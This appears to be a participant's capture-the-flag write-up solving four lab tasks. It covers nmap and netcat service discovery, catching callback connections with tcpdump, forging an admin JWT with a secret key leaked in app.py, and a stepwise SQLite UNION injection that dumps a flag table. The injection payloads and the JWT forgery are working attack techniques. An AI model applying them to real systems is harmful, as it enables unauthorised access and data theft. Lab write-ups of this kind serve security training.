For first task with message-send first of all i used nmap to scan all my subnet ips and it's ports
And i found that on ip 10.128.1.54 port 18 is opened (udp), also from task hint (18u) i understand that i
need to connect to it, i used nc with -u option, send a message and get back frist SpeishFlag

For second task - ghost in the shell, i use tcpdump to listen, and i see that 10.128.1.79 send me syn on port
13447 i opened with nc -k -p 13447 a listen on that port, i get a message on it but not the flag, i place this listen
in background and start tcpdump again, i see that after sending me message on this port 10.128.1.79 try to syn on new port
13035, i start listening on this port too and on it i get the flag

For third task - jwt-auth, i found ip 10.128.1.90 with port 5000 using nmap like in first task, after that i used
wireshark and see that login posts is to /api/login, then i used postman to register a new user to /api/register.
After i successfully registered my user i tried to login with them. i entered a wrong input (string in place of int)
my app crashes and i see that exist file app.py, i find this file using localhost:8080/app.py and in it i see the source code
Using https://jwt.io/ i changed my accessToken cookie and set isAdmin to true, secret_key = zhqVFxqoqlfbZv0AqHVVDfAuwWHsA1FE from app.py
then refreshed the page and in a html hidden p tag i found flag for this task.
app.py file i will also place in final archive with solutions
PS: with dirsearch i also found path /console but how i understand this is not for us)

For fourth task i found ip 10.128.1.133 with port 9090 using nmap like in first task, and i found that to insert sql injection
i need to use /add_to_cart/<injection> and then to acces cart to process saved injection.
- 4 OR sqlite_version() => dont give error result database version is SQLite
- http://localhost:8080/add_to_cart/4%20AND%20sqlite_version()%20LIKE%20'3%' => dont give error result vesion is SQLite 3 (other 2,4 etc rise error)
- Also i thing command is SELECT * FROM <table> WHERE <element> = (my_injection) because injection is as bollean value if i try something more complicated
also comment without ) dont work 
- There is 5 colons => 4) UNION SELECT 1,2,3,4,5--
- tables are products,employees,flagztzZhWO => 4) UNION SELECT 1,(SELECT group_concat(tbl_name) 
													FROM sqlite_master WHERE type='table' and tbl_name NOT like 'sqlite_%'),3,4,5--
- colons of flagztzZhWO are id,value5219 => 4) UNION SELECT 1,(SELECT GROUP_CONCAT(name) AS column_names FROM pragma_table_info('flagztzZhWO')),3,4,5--
- for flag (id 3 because i tried 1,2 that gives NaN, and 3 give me the flag) => 4) UNION SELECT 1,
																					(SELECT substr(value5219, 0, 400) FROM flagztzZhWO WHERE id = 3),3,4,5--
